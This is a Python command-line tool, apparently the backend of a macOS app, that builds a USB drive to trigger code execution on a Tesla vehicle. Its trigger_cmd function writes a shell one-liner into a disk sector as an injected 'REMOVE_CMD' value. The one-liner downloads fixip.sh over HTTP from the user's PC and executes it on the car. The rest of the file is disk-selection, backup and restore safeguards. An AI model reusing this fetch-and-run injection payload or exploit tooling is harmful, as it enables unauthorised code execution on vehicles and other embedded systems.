#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""制作/维护 Tesla REMOVE_CMD 触发 U 盘（macOS）。

只写 U 盘「倒数第 2 扇区」(512 字节)。不保证保留盘内原有文件：无法证明
目标区间空闲时默认拒绝，仅确认使用已备份的专用盘（--force-dedicated）才继续。
只支持有效 MBR/非 GPT 布局；目标落在 GPT 元数据区域的新写入与恢复均被禁止。
写入前把原扇区按带合法 UUID 介质标识/容量/块长/位置/布局/写后/载荷/严格时间戳的
v6（TRSBAK6 / trs-bak-6，含身份稳定标识与头部完整性）唯一原始备份格式原子写入并回读校验，成功后才修改原盘；
改盘失败用这份唯一原始备份回退；没有快照链或两阶段状态机。
同一磁盘已有有效原始备份时默认拒绝并提示「该盘已有原始备份，请先恢复或确认用途」；
覆盖需先取得当时候选/状态/实测布局，再以 --overwrite-backup --overwrite-candidate TOKEN --overwrite-state STATE --overwrite-layout LAYOUT 绑定确认；旧原件归档为 .old（不参与自动恢复）。
目标盘必须带可靠且不重复的合法 UUID；弱身份/占位/重复盘不列出、拒绝操作并在刷新清空选择。
自动恢复只在能唯一确定一份可信原始备份时进行；0 份/多份/不确定一律拒绝并提示人工核对；
显式 --bak 与自动恢复都只接受当前 v6 并校验强身份/布局/摘要；旧版 v2/v3/v4/v5 及裸 .bak 不兼容并列出路径（旧件保留、人工核对；重新制作只能备份当前盘面、无法找回历史内容）；残缺及 GPT 元数据布局备份一律拒绝。

子命令（供 SwiftUI app 调用）：
  --info                 输出 JSON 数组（可用盘/排除原因），成功退出码 0
  --preflight DEV        无提权预检（不提升权限，仅基于 diskutil 信息）：仅明确支持的
                         非 GPT MBR 布局返回 ok=true；未知/GPT/异常结果 forbidden=true 退出码 1；
                         返回 backup_state/has_backup/backup_candidate；普通用户无权限读共享备份目录时
                         返回 needs_elevated_check，由实际提权写入复核并绑定候选/状态确认。实际写入仍严格读盘校验
  --inspect DEV          输出单个 JSON 对象（ok=true/false）；失败退出码 1
  --diag DEV             输出单个 JSON 对象（ok=true/false）；失败退出码 1
  --restore DEV --yes [--bak F]  恢复唯一/显式原始备份；先核对期望再在设备锁内选择/校验备份，
                         必须 --yes；失败输出 ok=false JSON 且退出码 1
  --device DEV --ips "..." --yes [--force-dedicated]  写入；覆盖需绑定确认：
                         --overwrite-backup --overwrite-candidate TOKEN --overwrite-state STATE
                         失败 JSON ok=false（需确认时返回 backup_state/backup_candidate）
  --image/--size-mb/--hex  旧造整盘镜像路径（测试/离线，不触碰真实设备）
"""
import argparse
import subprocess
import sys
import os
import json
import time

import usbdisk
from netinfo import pc_ips


def trigger_cmd(ips):
    """下载到 fixip.new → chmod → mv 覆盖 → 执行并 exit；任何一步失败都不执行残留旧 fixip.sh。"""
    cmd = ("/bin/sh -c 'for H in %s; do "
           "curl -fsS -m 3 -o /home/tesla/fixip.new http://$H:8000/fixip.sh && "
           "chmod 755 /home/tesla/fixip.new && mv /home/tesla/fixip.new /home/tesla/fixip.sh && "
           "sh /home/tesla/fixip.sh && exit; done'" % ' '.join(ips))
    if len(cmd.encode('utf-8')) > 474:
        raise ValueError('触发命令长度 %d 字节，超过 474 字节上限' % len(cmd.encode('utf-8')))
    return cmd


def list_disks():
    """列出外接物理盘；与 validate_target/preflight 共用枚举与规范化 UUID 查重规则。"""
    nodes = usbdisk._external_physical_nodes()
    if nodes is None:
        return [dict(device='', error='无法枚举外接物理盘（diskutil 失败），无法核实可用盘', eligible=False)]
    res = []
    keys = []
    for n in nodes:
        try:
            info = usbdisk.disk_info(n)
            bps = info['bps'] or 512
            reason = usbdisk.eligible_reason(info)
            lba = None
            if reason == '':
                _, _, lba = usbdisk._payload_offset(info['total_bytes'], bps)
            item = dict(device=info['node'], model=info['model'],
                        sectors=info['sectors'],
                        size_gb=round(info['total_bytes'] / 1e9, 1),
                        bps=bps, lba=lba,
                        logical_blocks=(int(info['total_bytes']) // bps) if bps else 0,
                        in_sector=((info['total_bytes'] // 512 - 2) * 512) % bps if bps else 0,
                        total_bytes=int(info['total_bytes']),
                        media_id=info.get('media_id') or '',
                        id_source=info.get('id_source') or '',
                        eligible=(reason == ''))
            if reason:
                item['reason'] = reason
            res.append(item)
            # UUID 是否可核实与盘是否可写/只读资格独立：只读但 UUID 有效的同伴不影响其他盘
            keys.append(usbdisk._norm_uuid(info.get('uuid')))
        except Exception as e:
            res.append(dict(device=n, error=str(e), eligible=False,
                            reason='无法读取设备信息：%s' % e))
            keys.append('')
    # 与 validate_target 一致：任一外接盘无法核实 UUID 时，其它盘也不能证明唯一
    peer_unknown = any(not k for k in keys)
    id_counts = {}
    for k in keys:
        if k:
            id_counts[k] = id_counts.get(k, 0) + 1
    for it, key in zip(res, keys):
        if not it.get('eligible'):
            continue
        if not key:
            it['eligible'] = False
            it['reason'] = '无法核实可靠 UUID，已排除'
        elif id_counts.get(key, 0) > 1:
            it['eligible'] = False
            it['reason'] = '规范化 UUID 与其它外接盘重复（%s，克隆卷/换卡），无法区分，已排除' % key[:8]
        elif peer_unknown:
            it['eligible'] = False
            it['reason'] = '存在无法核实可靠 UUID 的其它外接盘，无法确认介质唯一性，已排除'
    return res


def inspect(dev, lba=None):
    data, info, real_lba = usbdisk.read_payload(dev)
    if lba is None:
        lba = real_lba
    has_cmd = b'E:REMOVE_CMD=' in data
    cmd = ''
    if has_cmd:
        cmd = data.split(b'E:REMOVE_CMD=', 1)[1].split(b'\n', 1)[0].decode('utf-8', 'replace')
    empty = all(b == 0 for b in data)
    return dict(device=info['node'], model=info['model'], lba=lba,
                total_sectors=info['sectors'], bps=info['bps'],
                has_cmd=has_cmd, empty=empty,
                cmd=cmd, hex=' '.join('%02x' % b for b in data[:128]))


def find_backup(dev):
    try:
        path, _, _ = usbdisk.find_backup_for_disk(dev)
        return path
    except Exception:
        return None


def preflight(dev):
    """无提权预检（不提升权限、不创建备份目录，仅基于 diskutil 信息与只读备份扫描）：
    先检查布局，仅明确支持的 MBR 允许进入确认；未知/GPT/异常一律 forbid；
    仅共享备份目录真实权限拒绝（EACCES/EPERM）返回 needs_elevated_check 推迟到提权端，
    其它目录错误返回 dir_error 并中止；旧版备份文件不计候选但列出路径。"""
    try:
        info = usbdisk.validate_target(dev)
    except Exception as e:
        return dict(ok=False, forbidden=True, state='forbidden',
                    reason='预检失败（%s）；请人工核对（未修改原盘）' % e,
                    has_backup=False, backup_state='error', backup_candidate='',
                    backup_reason=str(e), legacy_backup_files=[],
                    needs_overwrite_confirmation=False)
    content = str(info.get('content') or '').strip()
    norm = content.lower()
    if norm not in ('fdisk_partition_scheme', 'mbr_partition_scheme'):
        return dict(ok=False, forbidden=True, state='forbidden',
                    reason='不支持的布局（Content=%r）：仅支持非 GPT 的有效 MBR 布局；'
                           '预检不提升权限，不替代写入时的原始盘面严格校验' % content,
                    has_backup=False, backup_state='forbidden', backup_candidate='',
                    backup_reason='', legacy_backup_files=[],
                    needs_overwrite_confirmation=False)
    try:
        usage = usbdisk.backup_usage(info, None, deferred_ok=True)
    except Exception as e:
        return dict(ok=False, forbidden=True, state='forbidden',
                    reason='备份目录无法核实（%s）；请人工核对（未修改原盘）' % e,
                    has_backup=False, backup_state='dir_error', backup_candidate='',
                    backup_reason=str(e), legacy_backup_files=[],
                    needs_overwrite_confirmation=False)
    bstate = usage['state']
    breason = usage['reason']
    legacy_files = usage.get('legacy_files') or []
    if bstate == 'needs_elevated_check':
        return dict(ok=True, forbidden=False, state='confirm',
                    has_backup=False, backup_state='needs_elevated_check',
                    backup_candidate='', backup_reason=breason,
                    legacy_backup_files=[],
                    needs_overwrite_confirmation=False,
                    reason='备份目录仅属主可读，普通预检无法列出其中可能存在的旧版文件；实际写入时将以管理员身份'
                           '复核、收紧权限并报告发现的旧文件路径，如已有原始备份会再次明确确认（预检不提升权限）')
    if bstate in ('dir_error', 'uncertain', 'ambiguous'):
        return dict(ok=False, forbidden=True, state='forbidden',
                    reason='备份目录/候选无法核实：%s；请人工核对（未修改原盘）' % breason,
                    has_backup=(bstate == 'ambiguous'),
                    backup_state=bstate, backup_candidate='', backup_reason=breason,
                    legacy_backup_files=legacy_files,
                    needs_overwrite_confirmation=False)
    has_backup = bstate in ('needs_confirm', 'layout_changed')
    backup_candidate = usage.get('candidate') or ''
    reason = '目标盘为非 GPT MBR 布局；预检不提升权限，实际写入仍会严格核对分区/CRC/GUID/空闲并需确认专用盘'
    if legacy_files:
        if has_backup:
            reason += ('；另发现旧版文件（不参与候选/计数，已保留未改动）：'
                       + '、'.join(legacy_files))
        else:
            reason += ('；未发现合格 v6 备份；旧版备份不兼容，已保留旧件（未删除/改写），请人工核对；'
                       '重新制作备份只能备份当前盘面、无法找回历史内容；发现的旧文件：'
                       + '、'.join(legacy_files))
    return dict(ok=True, forbidden=False, state='confirm',
                has_backup=has_backup, backup_state=bstate,
                backup_candidate=backup_candidate, backup_reason=breason,
                legacy_backup_files=legacy_files,
                needs_overwrite_confirmation=has_backup,
                reason=reason)


def restore(dev, bak=None, confirmed=False, expect=None):
    if not confirmed:
        return dict(ok=False, msg='需要 --yes 明确确认恢复操作（未修改原盘）',
                    identity_mismatch=False)
    try:
        r = usbdisk.restore_auto(dev, expect=expect, bak_path=bak)
        path = r['backup']
        ws = r['write_state']
        if ws.startswith('未执行（已是原文）'):
            head = '盘面已是备份原文，无需写入；整块回读一致：%s' % os.path.basename(path)
        else:
            head = '已恢复原扇区并完整回读校验一致：%s' % os.path.basename(path)
        legacy_files = r.get('legacy_backup_files') or []
        note = ('；另发现旧版文件（不参与候选/计数，已保留未改动）：'
                + '、'.join(legacy_files)) if legacy_files else ''
        return dict(ok=True, lba=r['lba'], backup=path,
                    write_state=ws, verify_state=r['verify_state'],
                    rollback_state=r['rollback_state'], identity_mismatch=False,
                    legacy_backup_files=legacy_files,
                    msg='%s（写入=%s；验证=%s；回退=%s）%s'
                        % (head, r['write_state'], r['verify_state'], r['rollback_state'], note))
    except usbdisk.IdentityMismatch as e:
        return dict(ok=False, msg=str(e), identity_mismatch=True)
    except usbdisk.BackupConflict as e:
        return dict(ok=False, msg=str(e), identity_mismatch=False,
                    needs_overwrite_confirmation=e.state in ('needs_confirm', 'layout_changed'),
                    backup_state=e.state, backup_candidate=e.candidate,
                    backup_layout_sha256=e.layout_sha,
                    layout_sha256=e.layout_sha)
    except usbdisk.BackupStateError as e:
        return dict(ok=False, msg=str(e), identity_mismatch=False,
                    needs_overwrite_confirmation=False, backup_state=e.state)
    except PermissionError as e:
        return dict(ok=False, msg='写盘被内核拒绝：%s' % (str(e) or '权限不足'),
                    identity_mismatch=False)
    except Exception as e:
        return dict(ok=False, msg=str(e), identity_mismatch=False)


def diagnose(dev):
    """写盘可行性诊断：设备属性、挂载状态、两条写路径是否可打开。"""
    try:
        return dict(ok=True, **usbdisk.diagnose(dev))
    except Exception as e:
        return dict(ok=False, msg=str(e))


def _write_diag_log(dev, exc):
    """把完整诊断落到日志，避免 GUI 截断后看不到关键字段。
    写 app 私有目录（ssh_keys.run_dir()，不写进 App 包——那会破坏签名封条）。"""
    try:
        import ssh_keys
        d = diagnose(dev)
        d['error'] = str(exc)
        p = os.path.join(ssh_keys.run_dir(),
                         'usb_diag_%s_%s.log'
                         % (str(dev).split('/')[-1], time.strftime('%Y%m%d_%H%M%S')))
        with open(p, 'w', encoding='utf-8') as f:
            json.dump(d, f, ensure_ascii=False, indent=2)
        return p
    except Exception:
        return ''


def make_tail(dev, ips, yes, allow_dedicated=False, expect=None, overwrite_backup=False,
              overwrite_candidate=None, overwrite_state=None, overwrite_layout=None):
    if not yes:
        return dict(ok=False, msg='需要 --yes 确认', identity_mismatch=False)
    if not ips:
        return dict(ok=False, msg='没有候选 IP', identity_mismatch=False)
    try:
        r = usbdisk.write_tail(dev, trigger_cmd(ips).encode(),
                               allow_dedicated=allow_dedicated, expect=expect,
                               overwrite_backup=overwrite_backup,
                               overwrite_candidate=overwrite_candidate,
                               overwrite_state=overwrite_state,
                               overwrite_layout=overwrite_layout)
        return dict(ok=True, lba=r['lba'], backup=r['backup'],
                    model=r['info']['model'], sectors=r['info']['sectors'],
                    unmounted=r.get('unmounted') or [],
                    idle=r.get('idle'), idle_reason=r.get('idle_reason') or '',
                    in_sector=r.get('in_sector'), overwritten=r.get('overwritten', False),
                    archive_old=r.get('archive_old') or '',
                    layout_sha256=r.get('layout_sha256') or '',
                    backup_layout_sha256=r.get('layout_sha256') or '',
                    legacy_backup_files=r.get('legacy_backup_files') or [],
                    write_state=r['write_state'], verify_state=r['verify_state'],
                    rollback_state=r['rollback_state'], identity_mismatch=False)
    except usbdisk.IdentityMismatch as e:
        return dict(ok=False, msg=str(e), identity_mismatch=True)
    except usbdisk.BackupConflict as e:
        return dict(ok=False, msg=str(e), identity_mismatch=False,
                    needs_overwrite_confirmation=e.state in ('needs_confirm', 'layout_changed'),
                    backup_state=e.state, backup_candidate=e.candidate,
                    backup_layout_sha256=e.layout_sha,
                    layout_sha256=e.layout_sha)
    except usbdisk.BackupStateError as e:
        return dict(ok=False, msg=str(e), identity_mismatch=False,
                    needs_overwrite_confirmation=False, backup_state=e.state)
    except PermissionError as e:
        log = _write_diag_log(dev, e)
        return dict(ok=False, msg=str(e) or '权限不足',
                    diag_log=log, euid=os.geteuid(), identity_mismatch=False)
    except Exception as e:
        return dict(ok=False, msg=str(e), identity_mismatch=False)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--info', action='store_true')
    ap.add_argument('--preflight', metavar='DEV')
    ap.add_argument('--inspect', metavar='DEV')
    ap.add_argument('--diag', metavar='DEV')
    ap.add_argument('--restore', metavar='DEV')
    ap.add_argument('--bak')
    ap.add_argument('--device', metavar='DEV')
    ap.add_argument('--ips', default=None)
    ap.add_argument('--yes', action='store_true')
    ap.add_argument('--force-dedicated', action='store_true')
    ap.add_argument('--overwrite-backup', action='store_true')
    ap.add_argument('--overwrite-candidate')
    ap.add_argument('--overwrite-state')
    ap.add_argument('--overwrite-layout')
    ap.add_argument('--image', metavar='IMG')
    ap.add_argument('--size-mb', type=int, default=64)
    ap.add_argument('--hex', action='store_true')
    ap.add_argument('--lba', type=int, default=None)
    ap.add_argument('--expect-id', default=None)
    ap.add_argument('--expect-total', type=int, default=None)
    ap.add_argument('--expect-bps', type=int, default=None)
    ap.add_argument('--expect-lba', type=int, default=None)
    ap.add_argument('--expect-in-sector', type=int, default=None)
    a = ap.parse_args()

    expect = {}
    if a.expect_id is not None: expect['media_id'] = a.expect_id
    if a.expect_total is not None: expect['total_bytes'] = a.expect_total
    if a.expect_bps is not None: expect['bps'] = a.expect_bps
    if a.expect_lba is not None: expect['lba'] = a.expect_lba
    if a.expect_in_sector is not None: expect['in_sector'] = a.expect_in_sector
    expect = expect or None

    if a.info:
        print(json.dumps(list_disks(), ensure_ascii=False)); return
    if a.preflight:
        res = preflight(a.preflight)
        print(json.dumps(res, ensure_ascii=False))
        sys.exit(0 if res.get('ok') else 1)
    if a.inspect:
        try:
            res = dict(ok=True, **inspect(a.inspect, a.lba))
        except Exception as e:
            res = dict(ok=False, msg=str(e))
        print(json.dumps(res, ensure_ascii=False))
        sys.exit(0 if res.get('ok') else 1)
    if a.diag:
        res = diagnose(a.diag)
        print(json.dumps(res, ensure_ascii=False))
        sys.exit(0 if res.get('ok') else 1)
    if a.restore:
        res = restore(a.restore, a.bak, a.yes, expect)
        print(json.dumps(res, ensure_ascii=False))
        sys.exit(0 if res.get('ok') else 1)
    if a.device:
        ips = a.ips.split() if a.ips else pc_ips()
        res = make_tail(a.device, ips, a.yes, a.force_dedicated, expect, a.overwrite_backup,
                        a.overwrite_candidate, a.overwrite_state, a.overwrite_layout)
        print(json.dumps(res, ensure_ascii=False))
        sys.exit(0 if res.get('ok') else 1)

    # 旧造镜像路径（测试/离线）
    ips = a.ips.split() if a.ips else pc_ips()
    if not ips:
        sys.exit('[!] 没找到局域网 IP')
    sec = usbdisk.build_payload_sector(trigger_cmd(ips).encode())
    if a.hex:
        usbdisk.dump_hex(sec); return
    img = a.image or 'tesla_trigger.img'
    usbdisk.make_image(img, a.size_mb, sec, b'TESLACAM')
    print('[+] 镜像已生成: %s' % img)


if __name__ == '__main__':
    main()
